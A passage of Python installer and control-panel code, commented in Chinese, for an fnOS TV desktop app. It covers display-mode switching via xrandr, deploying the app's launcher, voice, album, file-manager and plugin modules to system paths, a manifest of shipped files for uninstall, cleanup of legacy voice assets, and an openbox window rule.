    """当前有没有原生电视应用正在跑（影视TV / 音乐TV / 红果……）。

    为什么要问：这些应用的窗口尺寸在启动那一刻按屏高/屏宽定死（影视TV 直接
    setFixedSize），中途换分辨率它们不会自己重排，画面会超出屏幕。面板切档前
    先看一眼，切换后如实提醒「退出重进才会按新尺寸重排」，而不是让用户对着一
    屏错位的画面猜。
    """
    pids = []
    try:
        names = os.listdir("/proc")
    except OSError:
        return []
    for name in names:
        if not name.isdigit():
            continue
        try:
            with open("/proc/%s/cmdline" % name, "rb") as fh:
                raw = fh.read(4096)
        except OSError:
            continue
        if not raw:
            continue
        toks = [t.decode("utf-8", "replace") for t in raw.split(b"\0") if t]
        for tok in toks:
            base = os.path.basename(tok)
            if not base.endswith("-run"):
                continue
            # 启动器是 `sh -c .../fn-xxx-run` 起的，argv[0] 是 sh，所以按整条
            # 命令行里的每个 token 认；本应用自己的 *-run 不算。
            if "/var/apps/fnos-desktop" in tok:
                continue
            pids.append(base)
            break
    return sorted(set(pids))


def display_state():
    """当前输出/档位/可选档位 + 面板里存的设置（给「显示」卡片用）。"""
    if not am_root():
        got = helper_json("display-state", timeout=40, default=None)
        return got if isinstance(got, dict) else {
            "ok": False, "error": "读取显示状态失败（特权 helper 未就绪）"}
    if tv_display is None:
        return {"ok": False, "error": "显示模块未加载：%s"
                % (DISPLAY_IMPORT_ERROR or "未知原因")}
    _rc, out = display_xrandr(["xrandr"], timeout=10)
    outs = tv_display.parse_xrandr_modes(out)
    name, info = tv_display.find_output(outs)
    if not info:
        return {"ok": False, "error": "没检测到已接显示器的输出（电视关了或线松了？）"}
    cur = info.get("current") or (None, None)
    conf = tv_display.read_conf(tv_display.DISPLAY_CONF)
    want = tv_display.desired_mode(conf, os.environ)
    modes = []
    for res, rates in info.get("modes") or []:
        modes.append({"res": res, "rates": sorted({round(r[0], 2) for r in rates},
                                                  reverse=True),
                      "wide": tv_display.is_wide_16_9(res)})
    auto = tv_display.decide(outs, "auto")
    return {
        "ok": True, "output": name,
        "current": cur[0], "rate": cur[1],
        "preferred": info.get("preferred"),
        "want": want, "modes": modes,
        "auto": ("%s@%g" % (auto["res"], auto["hz"])) if auto.get("res") else "",
    }


def display_apply(mode):
    """保存并立即应用。mode：auto / max / off / WxH@hz / WxH。"""
    if tv_display is None:
        raise ValueError("显示模块未加载：%s" % (DISPLAY_IMPORT_ERROR or "未知原因"))
    mode = str(mode or "auto").strip() or "auto"
    if not am_root():
        # 档位经固定投递文件交给 helper，再以 root 身份 runuser 到桌面用户执行 xrandr
        if not spool_write("display.mode", mode):
            raise ValueError("写显示档位失败（/run/fntv 不可用）")
        rc, out = helper("display-set", "saved", timeout=60)
        text = (out or "").strip()
        try:
            got = json.loads(text)
        except ValueError:
            got = None
        if rc != 0:
            raise ValueError("切换失败：%s" % (text[-160:] or "特权 helper 执行失败"))
        if isinstance(got, dict):
            return got
        return display_state()
    _rc, out = display_xrandr(["xrandr"], timeout=10)
    outs = tv_display.parse_xrandr_modes(out)
    _name, info = tv_display.find_output(outs)
    if not info:
        raise ValueError("没检测到已接显示器的输出")
    low = mode.lower()
    if low not in ("auto", "max", "off"):
        res, hz = tv_display.parse_display_target(mode, info)
        if not res:
            raise ValueError("这台显示器没有这个档位：%s" % mode)
        mode = ("%s@%g" % (res, hz)) if hz else res
    conf = tv_display.read_conf(tv_display.DISPLAY_CONF)
    conf["mode"] = mode
    conf["updated"] = time.strftime("%Y-%m-%d %H:%M:%S")
    try:
        os.makedirs(os.path.dirname(tv_display.DISPLAY_CONF), exist_ok=True)
        atomic_write(tv_display.DISPLAY_CONF,
                     json.dumps(conf, ensure_ascii=False), mode=0o644)
    except OSError as exc:
        raise ValueError("写显示配置失败：%s" % exc)
    # 立刻生效，不等启动器下一次复查
    decision = tv_display.decide(outs, mode)
    if decision["res"] and decision["switch"]:
        args = ["xrandr", "--output", decision["output"], "--mode", decision["res"]]
        if decision["hz"]:
            args += ["--rate", "%.2f" % decision["hz"]]
        rc, out2 = display_xrandr(args, timeout=20)
        if rc != 0:
            log("显示模式切换失败：%s" % out2.strip()[:200])
            raise ValueError("切换失败：%s" % out2.strip()[:120])
        log("显示模式已切到 %s@%s（%s）"
            % (decision["res"], decision["hz"], decision["why"]))
    state = display_state()
    running = native_apps_running()
    if running and decision.get("switch"):
        # 应用窗口尺寸是启动时定死的，换档后它们会错位
        state["warn"] = ("已切换。%s 还开着，它们按旧尺寸画的，退出重进才会排满新屏幕。"
                        % "、".join(running[:3]))
    return state


# ---------------------------------------------------- 自 ship 部署文件清单

# 单一权威：本应用自己往系统里放的所有文件（都不属于任何 apt 包）。
# 两个消费者：
#   ① 部署端（ensure_tv_session 末尾）→ 写 /var/lib/fnos-desktop/ship_files.txt；
#   ② 卸载端（cmd/uninstall_callback，那时应用目录已删、只剩 bash）→ 照单删。
# 1.10.0 的卸载清单是手抄在 bash 里的，漏了 fnos-tv-live-native、
# fnos-tv-voice-*.py 等 7 个文件，重装/升级前一直占着 /usr/local/bin。
SHIP_STATE_DIR = "/var/lib/fnos-desktop"
SHIP_MANIFEST = SHIP_STATE_DIR + "/ship_files.txt"

SHIP_PATHS = [
    # /usr/local/bin 下的可执行与模块：会话运行期只认这里（升级会删掉 /var/apps 重来）
    TV_LAUNCHER,
    "/usr/local/bin/tv_display.py",
    TV_SESSION,
    "/usr/local/bin/fnos-tv-openbox-rc.xml",
    LIVE_NATIVE_RUN,
    "/usr/local/bin/fnos-tv-live-native.py",
    MEDIA_TV_RUN,
    MEDIA_TV_DIR,
    TV_VOLUME_MODULE,
    "/usr/local/bin/native_player.py",
    "/usr/local/bin/vaapi_gpu.py",
    # 遥控器语音键：启动器直接读 /dev/input，模块漏部署就完全静默
    "/usr/local/bin/tv_remote_keys.py",
    # 语音问答：TV 端请求面板 /api/ai/chat 的小客户端
    "/usr/local/bin/fnos-tv-voice-ai.py",
    # 本机回环口令模块（启动器与上面几个客户端 import）
    "/usr/local/bin/local_auth.py",
    "/usr/local/bin/tv_inject.js",
    TV_NATIVE_JS_PATH,
    TV_PLAYER_REMOTE_PATH,
    TV_LOGIN_HELPER_PATH,
    # 语音：后台进程 + 意图模块
    "/usr/local/bin/fnos-tv-voice-input.py",
    "/usr/local/bin/fnos-tv-asr-server.py",
    "/usr/local/bin/fnos-tv-voice-trigger",
    "/usr/local/bin/fnos-tv-voice-music.py",
    "/usr/local/bin/fnos_tv_voice_intent.py",
    # 插件体系（清单/宿主/磁贴/SDK/安装 CLI）
    "/usr/local/bin/fnos_tv_plugin.py",
    "/usr/local/bin/fnos_tv_plugin_host.py",
    "/usr/local/bin/fnos_tv_tile.py",
    "/usr/local/bin/fnos_tv_pet.py",
    "/usr/local/bin/pet_rig.py",
    "/usr/local/bin/fnos_tv_pet_rig.py",
    "/usr/local/bin/tv_home_grid.py",
    "/usr/local/bin/fntv_plugin.py",
    "/usr/local/bin/fnos-tv-plugin",
    # 公共契约包（装到 /usr/local/bin，与各入口脚本同目录）
    "/usr/local/bin/fntv_contracts",
    # 三个本地后端（直播 / 相册 / 光鸭反代）
    "/usr/local/bin/fnos-tv-live",
    "/usr/local/bin/fnos-tv-album",
    "/usr/local/bin/fnos-tv-guangya",
    # 文件管理后端
    "/usr/local/bin/fnos-tv-files",
    # 素材与配置镜像、离线语音引擎
    "/usr/local/share/fnos-tv",
    # 会话入口
    TV_XSESSIONS,
]

# 系统级修复项：保留模式必须留（README 承诺「系统配置全部保留」），仅彻底卸载才删。
SYS_PATHS = [
    # 插件是用户数据：升级/保留式卸载都不能动，只有彻底卸载才清
    "/var/lib/fnos-tv",
    LIGHTDM_DROPIN,
    LIGHTDM_OVERRIDE,
    XDG_PROFILE,
    AUDIO_HELPER,
    XORG_DISPLAY_CONF,
]


def record_ship_paths():
    """把自 ship 路径落成清单，供卸载阶段（应用目录已删）照单清理。

    写不进去不算致命：卸载端还有 /usr/local/bin/fnos-tv-* 前缀兜底。
    """
    try:
        os.makedirs(SHIP_STATE_DIR, exist_ok=True)
        atomic_write(SHIP_MANIFEST,
                     "".join(p + "\n" for p in SHIP_PATHS), mode=0o644)
    except OSError as exc:
        log("部署清单写入失败：%r（卸载将退回前缀兜底）" % (exc,))


def _is_files_server_cmd(cmd, cwd=""):
    """cmdline/cwd 是不是本包的 TV 文件管理后端（8768）。

    手工排查时有人是在目录里 `python3 server.py` 起的，cmdline 里没有目录名，
    只看 cmdline 会漏掉——所以连 cwd 一起看。
    """
    cmd = cmd or ""
    if "server.py" not in cmd:
        return False
    return "fnos-tv-files" in cmd or "fnos-tv-files" in (cwd or "")


def _reap_files_server():
    """收掉正在跑的 TV 文件管理后端（8768）。

    应用中心升级时 panel 会 rmtree + copytree 整个 /usr/local/bin/fnos-tv-files，
    但旧进程已经把代码读进内存、继续用删掉的 inode 服务，于是「装完新版还是
    旧行为」（真机踩过：1.11.14 装完分区仍是两项）。这里按 cmdline 找进程收掉，
    文件管理下次打开时由启动器按需拉起新代码。
    """
    killed = []
    for entry in os.listdir("/proc"):
        if not entry.isdigit():
            continue
        try:
            with open("/proc/%s/cmdline" % entry, "rb") as fh:
                cmd = fh.read().replace(b"\0", b" ").decode("utf-8", "replace")
        except OSError:
            continue
        try:
            cwd = os.readlink("/proc/%s/cwd" % entry)
        except OSError:
            cwd = ""
        if _is_files_server_cmd(cmd, cwd):
            try:
                os.kill(int(entry), signal.SIGTERM)
                killed.append(int(entry))
            except OSError:
                pass
    if killed:
        log("TV 文件管理后端旧进程已停止：%s" % killed)
    return killed


def ensure_compositor():
    """装一个轻量合成器：语音浮层的真 ARGB 透明要靠它。

    picom 优先 —— 它带 kernel/gaussian 真模糊，浮层是一块磨砂玻璃；xcompmgr
    更轻但没有模糊，只当退路。两个都装不上也不让安装失败：启动器发现没有
    合成器会自己退回抓屏磨砂，只是观感差一档。
    """
    for name in ("picom", "xcompmgr"):
        if shutil.which(name):
            log("合成器已就绪：%s" % name)
            return True
    for name in ("picom", "xcompmgr"):
        try:
            if apt_install([name]) and shutil.which(name):
                log("已安装合成器：%s" % name)
                return True
        except Exception as exc:      # noqa: BLE001 — 合成器是锦上添花
            log("合成器 %s 安装失败：%r" % (name, exc))
    log("没有可用的合成器，语音浮层退回抓屏磨砂")
    return False


# 精简版不再随包发的语音资源。老版本装过就会一直留在
# /usr/local/share/fnos-tv 里——那目录不在包内，卸载/升级都不会自动清。
#   srt_tools + bin/srt*、bin/tqdm   srt 包的命令行小工具，我们不用
# 注意 srt.py 和 tqdm 必须留着：vosk 的 __init__ 里 import 了它们，删了
# 连 import vosk 都会失败（实测 2026-12-08）。所以只清 CLI 工具。
# sense-voice 与 voice-py/sherpa_onnx 现在由面板「语音模型」按需下载，
# 是用户自己下的资产：升级时必须留着，删掉等于让人重下 250MB。
LEGACY_VOICE_DIRS = ("voice-py/srt_tools",)
LEGACY_VOICE_FILES = ("voice-py/bin/srt", "voice-py/bin/srt-deduplicate",
                      "voice-py/bin/srt-fixed-timeshift",
                      "voice-py/bin/srt-linear-timeshift",
                      "voice-py/bin/srt-lines-matching", "voice-py/bin/srt-mux",
                      "voice-py/bin/srt-normalise", "voice-py/bin/srt-play",
                      "voice-py/bin/srt-process", "voice-py/bin/tqdm")
LEGACY_VOICE_GLOBS = ()


def _path_mb(path):
    total = 0
    for root, _dirs, files in os.walk(path):
        for name in files:
            try:
                total += os.path.getsize(os.path.join(root, name))
            except OSError:
                pass
    return total / 1024.0 / 1024.0


def keep_voice_assets():
    """清掉精简版已经不需要的语音资源，返回释放的 MB。

    只在确实存在时才动手，失败只记日志：这一步不该挡住安装。
    """
    root = "/usr/local/share/fnos-tv"
    freed = 0.0
    for rel in LEGACY_VOICE_DIRS:
        path = os.path.join(root, rel)
        if not os.path.isdir(path):
            continue
        size = _path_mb(path)
        shutil.rmtree(path, ignore_errors=True)
        if os.path.isdir(path):
            log("旧语音资源没删干净：%s" % path)
            continue
        freed += size
        log("已清理旧语音资源 %s（%.0fMB）" % (rel, size))
    for rel in LEGACY_VOICE_FILES:
        path = os.path.join(root, rel)
        if not os.path.isfile(path):
            continue
        try:
            size = os.path.getsize(path) / 1024.0 / 1024.0
            os.unlink(path)
            freed += size
            log("已清理旧语音资源 %s（%.1fMB）" % (rel, size))
        except OSError as exc:
            log("清理 %s 失败：%r" % (rel, exc))
    for pattern in LEGACY_VOICE_GLOBS:
        for path in glob.glob(os.path.join(root, pattern)):
            try:
                size = _path_mb(path)
                shutil.rmtree(path, ignore_errors=True)
                freed += size
                log("已清理旧语音资源 %s（%.1fMB）"
                    % (os.path.relpath(path, root), size))
            except OSError as exc:
                log("清理 %s 失败：%r" % (path, exc))
    return freed


def ensure_tv_session():
    """部署 TV 桌面的会话入口与启动器（install 时与升级补装时都会跑）。"""
    # 旧版随包模型必须在 ensure_tv_assets 重铺资源前搬走：那个目录是随包
    # 资源，安装时会被整体清掉重建，晚一步就没得搬了。
    try:
        voice_migrate_legacy()
    except Exception as _exc:          # noqa: BLE001 — 迁移失败不挡安装
        log("旧版语音模型迁移异常：%r" % (_exc,))
    ensure_display_gpu_xorg()
    ensure_tv_assets()
    try:
        sync_icons_now()
    except Exception as _exc:
        log("升级后补图标异常：%r" % (_exc,))
    try:
        ensure_live_native()
    except Exception as _exc:
        log("原生直播部署异常：%r" % (_exc,))
    try:
        ensure_media_tv()
    except Exception as _exc:
        log("影视TV 部署异常：%r" % (_exc,))
    # 0) 合成器：语音浮层的真透明靠它，装不上就退回抓屏
    try:
        ensure_compositor()
    except Exception as _exc:
        log("合成器部署异常：%r" % (_exc,))
    # 1) 会话入口：lightdm 认的是 /usr/share/xsessions 下的 .desktop 文件名
    atomic_write(TV_XSESSIONS, TV_XSESSIONS_BODY, mode=0o644)
    # 2) 启动器：从应用目录拷到 /usr/local/bin。
    #    会话运行期不引用应用目录：应用升级时 fnOS 会先删再建
    #    /var/apps/fnos-desktop/target，若启动器还住在里面，正在跑的 TV
    #    会话会随文件消失而死。/usr/local/bin 里的副本与升级完全解耦。
    # 直播后端部署：server.py + 静态资源 -> /usr/local/bin/fnos-tv-live/
    # （与升级解耦；源缺失只降级直播入口，不影响其它功能）
    import shutil as _sh
    live_src = os.path.join(APPDEST, "www", "tv")
    live_dst = "/usr/local/bin/fnos-tv-live"
    try:
        if os.path.isdir(live_src):
            if os.path.isdir(live_dst):
                _sh.rmtree(live_dst)
            _sh.copytree(live_src, live_dst)
            for root, _dirs, files in os.walk(live_dst):
                for f in files:
                    os.chmod(os.path.join(root, f), 0o644)
            os.chmod(live_dst, 0o755)
            log("TV 直播后端已部署：" + live_dst)
        else:
            log("TV 直播后端源缺失：%s（直播入口将不可用）" % live_src)
    except Exception as e:
        log("TV 直播后端部署失败：" + repr(e))

    # 相册后端部署：server.py + static + album_client -> /usr/local/bin/fnos-tv-album/
    album_src = os.path.join(APPDEST, "www", "album")
    album_dst = "/usr/local/bin/fnos-tv-album"
    try:
        if os.path.isdir(album_src):
            if os.path.isdir(album_dst):
                _sh.rmtree(album_dst)
            _sh.copytree(album_src, album_dst)
            # 会话模块只有 app/server 下一份；www/album 不再自带副本
            for mod in ("album_client.py", "cdp_cookies.py", "fnos_login.py",
                        "tls_pin.py", "tvuser.py"):
                mod_src = os.path.join(APPDEST, "server", mod)
                if os.path.isfile(mod_src):
                    _sh.copyfile(mod_src, os.path.join(album_dst, mod))
            for root, _dirs, files in os.walk(album_dst):
                for f in files:
                    os.chmod(os.path.join(root, f), 0o644)
            os.chmod(album_dst, 0o755)
            log("TV 相册后端已部署：" + album_dst)
        else:
            log("TV 相册后端源缺失：%s（相册入口将不可用）" % album_src)
    except Exception as e:
        log("TV 相册后端部署失败：" + repr(e))

    # 文件管理后端部署：server.py + static + 相册同源的会话模块 -> /usr/local/bin/fnos-tv-files
    files_src = os.path.join(APPDEST, "www", "files")
    files_dst = "/usr/local/bin/fnos-tv-files"
    try:
        if os.path.isdir(files_src):
            if os.path.isdir(files_dst):
                _sh.rmtree(files_dst)
            _sh.copytree(files_src, files_dst)
            for mod in ("album_client.py", "cdp_cookies.py", "fnos_login.py",
                        "tls_pin.py", "tvuser.py"):
                src_mod = os.path.join(APPDEST, "server", mod)
                if os.path.isfile(src_mod):
                    _sh.copyfile(src_mod, os.path.join(files_dst, mod))
            for root, _dirs, files in os.walk(files_dst):
                for f in files:
                    os.chmod(os.path.join(root, f), 0o644)
            os.chmod(files_dst, 0o755)
            log("TV 文件管理后端已部署：" + files_dst)
            # 升级后旧进程还守着被 rmtree 掉的旧代码（inode 仍在内存里），
            # 用户装完新版看到的还是旧行为。部署完就把 8768 的服务收掉，
            # 下次打开文件管理由启动器按需拉起新代码（真机踩过）。
            try:
                _reap_files_server()
            except Exception as e:
                log("TV 文件管理后端重启失败：" + repr(e))
        else:
            log("TV 文件管理后端源缺失：%s（文件管理入口将不可用）" % files_src)
    except Exception as e:
        log("TV 文件管理后端部署失败：" + repr(e))

    # 光鸭云盘反代部署：server/guangya_proxy.py -> /usr/local/bin/fnos-tv-guangya/server.py
    try:
        gy_src = os.path.join(APPDEST, "server", "guangya_proxy.py")
        gy_dir = "/usr/local/bin/fnos-tv-guangya"
        if os.path.isfile(gy_src):
            os.makedirs(gy_dir, exist_ok=True)
            _sh.copyfile(gy_src, os.path.join(gy_dir, "server.py"))
            os.chmod(os.path.join(gy_dir, "server.py"), 0o644)
            os.chmod(gy_dir, 0o755)
            log("TV 光鸭云盘反代已部署：" + gy_dir)
        else:
            log("TV 光鸭云盘反代源缺失：%s" % gy_src)
    except Exception as e:
        log("TV 光鸭云盘反代部署失败：" + repr(e))
    src = os.path.join(APPDEST, "server", "fnos-tv-launcher.py")
    if not os.path.exists(src):
        log("TV 启动器源文件缺失：%s，无法部署" % src)
        return False
    shutil.copyfile(src, TV_LAUNCHER)
    os.chmod(TV_LAUNCHER, 0o755)
    # 语音输入后台：独立进程，启动器只按绝对路径拉起。放 /usr/local/bin
    # 同样是为了升级时不被 /var/apps 的删目录带走。
    voice_files = (
        ("voice_input.py", "fnos-tv-voice-input.py", 0o755),
        # 常驻识别服务：模型在桌面会话里只加载一次，语音键不再每次重载
        ("voice_asr_server.py", "fnos-tv-asr-server.py", 0o755),
        ("voice_trigger.py", "fnos-tv-voice-trigger", 0o755),
        ("music_voice.py", "fnos-tv-voice-music.py", 0o755),
        ("fnos_tv_voice_intent.py", "fnos_tv_voice_intent.py", 0o644),
        # 常驻唤醒词监听（启动器按绝对路径拉起）
        ("wake_word.py", "fnos-tv-wake-word.py", 0o755),
        # 麦克风选源 + 回声消除：语音键和唤醒共用，少一份就有一路听回环
        ("tv_audio_sources.py", "tv_audio_sources.py", 0o644),
        # 语音能力声明：启动器/面板共用的 schema 与匹配（纯标准库，0644 即可）
        ("fnos_tv_voice_registry.py", "fnos_tv_voice_registry.py", 0o644),
        # socket / http 落地调用器（启动器用 QProcess 起，必须可执行）
        ("voice_call.py", "fnos-tv-voice-call", 0o755),
        # 应用安装时登记自己语音能力的 CLI（第三方应用的 install_callback 调）
        ("tv_voice_register.py", "fnos-tv-voice-register", 0o755),
        # 显示模式：解析 xrandr / 挑档位 / 读写 display.json，启动器与面板共用
        ("tv_display.py", "tv_display.py", 0o644),
        # 插件体系：清单/注册表、进程宿主、磁贴渲染、作者 SDK、安装 CLI。
        # 启动器按 import 名字加载前四个，所以文件名不能改。
        ("fnos_tv_plugin.py", "fnos_tv_plugin.py", 0o644),
        ("fnos_tv_plugin_host.py", "fnos_tv_plugin_host.py", 0o644),
        # 本机回环口令（审计 FNTV-17）：启动器、语音问答客户端、光鸭反代、
        # 语音登记 CLI 都要带这个头，模块得跟它们同目录（/usr/local/bin）。
        ("local_auth.py", "local_auth.py", 0o644),
        ("fnos_tv_tile.py", "fnos_tv_tile.py", 0o644),
        # 宠物（kind=pet）：启动器那条 import 是四连，少这一个整组都废——
        # 表现是天气/仪表盘磁贴一起消失，日志只有一行「插件模块未加载」。
        # 2.7.20 装机就是这个样子（漏在本表里）。
        ("fnos_tv_pet.py", "fnos_tv_pet.py", 0o644),
        ("pet_rig.py", "pet_rig.py", 0o644),
        ("fnos_tv_pet_rig.py", "fnos_tv_pet_rig.py", 0o644),
        # 首页 5×4 网格的落位算法：启动器和面板共用（面板拖动预览要跟电视一致）
        ("tv_home_grid.py", "tv_home_grid.py", 0o644),
        ("fntv_plugin.py", "fntv_plugin.py", 0o644),
        ("tv_plugin_register.py", "fnos-tv-plugin", 0o755),
    )
    # 公共契约包：所有进程都 import 它，整目录铺到 /usr/local/bin
    # （入口脚本同目录，import 直接能找到）并留一份在 /usr/lib/fntv/python。
    contracts_src = os.path.join(APPDEST, "lib", "fntv_contracts")
    if os.path.isdir(contracts_src):
        for dst_dir in ("/usr/local/bin/fntv_contracts",
                        "/usr/lib/fntv/python/fntv_contracts"):
            try:
                if os.path.isdir(dst_dir):
                    _sh.rmtree(dst_dir)
                _sh.copytree(contracts_src, dst_dir,
                             ignore=_sh.ignore_patterns("__pycache__", "*.pyc"))
                for root, _dirs, files in os.walk(dst_dir):
                    os.chmod(root, 0o755)
                    for f in files:
                        os.chmod(os.path.join(root, f), 0o644)
                log("契约包已部署：" + dst_dir)
            except Exception as e:                 # noqa: BLE001
                log("契约包部署失败（%s）：%r" % (dst_dir, e))
    else:
        log("契约包源缺失：%s（所有进程将无法启动）" % contracts_src)

    for src_name, dst_name, mode in voice_files:
        src_path = os.path.join(APPDEST, "server", src_name)
        dst_path = os.path.join("/usr/local/bin", dst_name)
        if os.path.exists(src_path):
            shutil.copyfile(src_path, dst_path)
            os.chmod(dst_path, mode)
        else:
            log("%s 缺失，对应语音能力不可用（不影响启动）" % src_name)
    # 离线识别：Vosk 中文小模型 + 内嵌 Python 依赖，TTS 与拼音表给唤醒回应语用。
    # 安装会清空 /usr/local/share/fnos-tv（实测升级后整个目录被删，只剩下次生成的
    # assets），所以每次 install 都要补；模型目录已在则跳过，避免反复拷 66MB。
    # voice-py 是 Python 依赖目录：升级后如果还在（部分升级路径不删）也要增量
    # 合并，不能整段跳过，否则新版补进去的模块会缺席。
    voice_assets = os.path.join(APPDEST, "server", "voice-assets")
    for name in ("voice-py", "vosk-model-small-cn-0.22", "tts", "pinyin"):
        src_path = os.path.join(voice_assets, name)
        dst_path = os.path.join("/usr/local/share/fnos-tv", name)
        if not os.path.isdir(src_path):
            continue
        if os.path.isdir(dst_path) and name != "voice-py":
            continue
        try:
            shutil.copytree(src_path, dst_path, dirs_exist_ok=(name == "voice-py"))
            for root, _dirs, files in os.walk(dst_path):
                os.chmod(root, 0o755)
                for f in files:
                    fp = os.path.join(root, f)
                    exe = f.endswith(".so") or ".so." in f or f == "espeak-ng"
                    os.chmod(fp, 0o755 if exe else 0o644)
            log("离线语音引擎已部署：%s" % name)
        except Exception as exc:      # noqa: BLE001 — 语音次要，别拖垮桌面安装
            log("离线语音引擎部署失败 %s：%r" % (name, exc))
    # 桌面宠物的贴图（骨骼版「豆芽」）：宠物插件必须是单文件、不允许带图片目录，
    # 所以贴图随包发到 /usr/local/share/fnos-tv/pet/<id>/，由启动器按 id 找。
    pet_assets = os.path.join(APPDEST, "server", "pet-assets")
    if os.path.isdir(pet_assets):
        for name in sorted(os.listdir(pet_assets)):
            src_path = os.path.join(pet_assets, name)
            if not os.path.isdir(src_path):
                continue
            dst_path = os.path.join("/usr/local/share/fnos-tv/pet", name)
            try:
                shutil.copytree(src_path, dst_path, dirs_exist_ok=True)
                for root, _dirs, files in os.walk(dst_path):
                    os.chmod(root, 0o755)
                    for f in files:
                        os.chmod(os.path.join(root, f), 0o644)
                log("宠物贴图已部署：pet/%s" % name)
            except Exception as exc:      # noqa: BLE001 — 贴图缺失只是没宠物，不许拖垮安装
                log("宠物贴图部署失败 %s：%r" % (name, exc))
    # 必须放在拷贝之后：voice-py 是增量合并，包里已经不带 sense/ sherpa 了，
    # 旧文件不会因为「新版没有」而消失，只能显式删。
    freed = keep_voice_assets()
    if freed > 0:
        log("精简版语音资源回收 %.0fMB" % freed)
    try:
        voice_migrate_legacy()
    except Exception as _exc:          # noqa: BLE001 — 迁移失败不挡安装
        log("旧版语音模型迁移异常：%r" % (_exc,))
    # 目录已存在时上面的拷贝整段跳过，但可执行位必须每次都对上：升级到这里
    # 的用户，tts 目录是上一版留下的 644 二进制，合成会直接 EACCES。
    tts_bin = "/usr/local/share/fnos-tv/tts/espeak-ng"
    if os.path.isfile(tts_bin):
        try:
            os.chmod(tts_bin, 0o755)
        except OSError:
            pass
    # 原生播放接管模块（H.265 → mpv）：启动器从同目录 import，必须一起部署
    np_src = os.path.join(APPDEST, "server", "native_player.py")
    if os.path.exists(np_src):
        np_dst = "/usr/local/bin/native_player.py"
        shutil.copyfile(np_src, np_dst)
        os.chmod(np_dst, 0o644)
        log("TV 原生播放模块已部署：" + np_dst)
    # 播放器控制条（自绘 ass 底栏）：native_player 按自身路径 --script= 加载，
    # 漏部署就退回 mpv 自带的一条细线（真机反馈「简陋」）。
    osc_src = os.path.join(APPDEST, "server", "fnos_osc.lua")
    if os.path.exists(osc_src):
        osc_dst = "/usr/local/bin/fnos_osc.lua"
        shutil.copyfile(osc_src, osc_dst)
        os.chmod(osc_dst, 0o644)
        log("TV 播放器控制条已部署：" + osc_dst)
    else:
        log("fnos_osc.lua 缺失，播放器退回 mpv 自带 OSC")
    # 显示 GPU 选择模块：启动器/native_player/直播都从同目录 import。
    # 漏了它，native_player 会静默退回 auto-safe，跨卡/软解问题又回来。
    vg_src = os.path.join(APPDEST, "server", "vaapi_gpu.py")
    if os.path.exists(vg_src):
        vg_dst = "/usr/local/bin/vaapi_gpu.py"
        shutil.copyfile(vg_src, vg_dst)
        os.chmod(vg_dst, 0o644)
        log("TV 显示 GPU 选择模块已部署：" + vg_dst)
    else:
        log("native_player.py 缺失，H.265 原生接管不可用（不影响启动）")
    # 遥控器语音键模块：启动器从同目录 import。漏部署的话 tv_remote_keys
    # 为 None，语音键一路静默 —— 正是这次要根治的那种「按了没反应也没日志」。
    rk_src = os.path.join(APPDEST, "server", "tv_remote_keys.py")
    if os.path.exists(rk_src):
        rk_dst = "/usr/local/bin/tv_remote_keys.py"
        shutil.copyfile(rk_src, rk_dst)
        os.chmod(rk_dst, 0o644)
        log("TV 遥控器按键模块已部署：" + rk_dst)
    else:
        log("tv_remote_keys.py 缺失，遥控器语音键不可用（不影响启动）")
    # 语音问答：启动器用 QProcess 拉它，它再去请求面板的 /api/ai/chat。
    # 漏部署不影响启动，只会让「问一下…」一直转圈，所以日志里写明。
    ai_src = os.path.join(APPDEST, "server", "voice_ai.py")
    if os.path.exists(ai_src):
        ai_dst = "/usr/local/bin/fnos-tv-voice-ai.py"
        shutil.copyfile(ai_src, ai_dst)
        os.chmod(ai_dst, 0o644)
        log("TV 语音问答模块已部署：" + ai_dst)
    else:
        log("voice_ai.py 缺失，语音问答不可用（不影响启动）")
    # 音量模块：启动器/直播/播放器共用的唯一实现 + 会话级抓键，必须同目录
    if ensure_tv_volume():
        log("TV 音量模块已部署：" + TV_VOLUME_MODULE)
    # TV 注入/焦点/播放器 JS：启动器按自身路径加载，必须同目录部署。
    # tv_inject.js 曾漏部署 → 启动器只能回退到内嵌旧副本（与磁盘差 64 行，
    # 登录页跳过、8765 让路等修复全部失效），这是「改完不生效」的根因。
    for name, dest in (("tv_inject.js", "/usr/local/bin/tv_inject.js"),
                       ("tv_native.js", TV_NATIVE_JS_PATH),
                       ("tv_player_remote.js", TV_PLAYER_REMOTE_PATH),
                       ("tv_login_helper.js", TV_LOGIN_HELPER_PATH)):
        src_extra = os.path.join(APPDEST, "server", name)
        if os.path.exists(src_extra):
            shutil.copyfile(src_extra, dest)
            os.chmod(dest, 0o644)
        else:
            log(name + " 缺失，对应功能降级（不影响启动）")
    atomic_write(TV_SESSION, TV_SESSION_BODY, mode=0o755)
    ensure_openbox_rc()
    log("已部署 TV 会话入口与启动器：%s" % TV_LAUNCHER)
    # 部署完立刻落清单：卸载时应用目录已不存在，只有这份清单能把上面这些
    # 文件（含以后新增的）点对点清掉。
    record_ship_paths()
    return True


TV_OPENBOX_RC = "/usr/local/bin/fnos-tv-openbox-rc.xml"


def ensure_openbox_rc():
    """生成 openbox 配置：kiosk 窗口无边框 + 普通层。

    为什么不用 Qt 的 FramelessWindowHint：xcb 平台下它会加
    _KDE_NET_WM_WINDOW_TYPE_OVERRIDE，openbox 把这种窗口当「不受管理、永远
    置顶」，mpv 的 --ontop 叠层永远被压在下面——而 A 级 shim（mpv 只当渲染层，
    叠在网页 <video> 区域上）必须能让 mpv 盖住启动器。
    所以改由窗口管理器按 class 规则去边框，窗口本身保持普通类型。
    """
    try:
        with open("/etc/xdg/openbox/rc.xml", encoding="utf-8") as fh:
            txt = fh.read()
    except OSError as exc:
        log("读取 openbox 配置失败（用系统默认）：%r" % (exc,))
        return False
    rule = ('    <application class="fnos-tv-launcher">\n'
            '      <decor>no</decor>\n'
            '      <layer>normal</layer>\n'
            '    </application>\n')
    if 'class="fnos-tv-launcher"' not in txt:
        marker = "</applications>"
        if marker not in txt:
            log("openbox 配置里没有 </applications>，跳过规则注入")
            return False
        txt = txt.replace(marker, rule + "  " + marker, 1)
    atomic_write(TV_OPENBOX_RC, txt, mode=0o644)
    return True


# 清单结构版本。1 = 老版本（自动扫描把 /var/apps 里能打开的全塞进来，真机攒到过
# 30 多条）；2 = 精简版，只认用户手动添加的三个默认项。升级时按 1→2 收敛一次。
TV_APPS_SCHEMA = 2

# 精简版默认只给三个应用：这是「电视一开机就能用」的最小集合。
# 音乐 / 光鸭云盘 / 文件管理 / 桌面面板都不再占磁贴（面板本体照旧自启）。
DEFAULT_TV_APP_NAMES = ("影视TV", "直播", "相册")

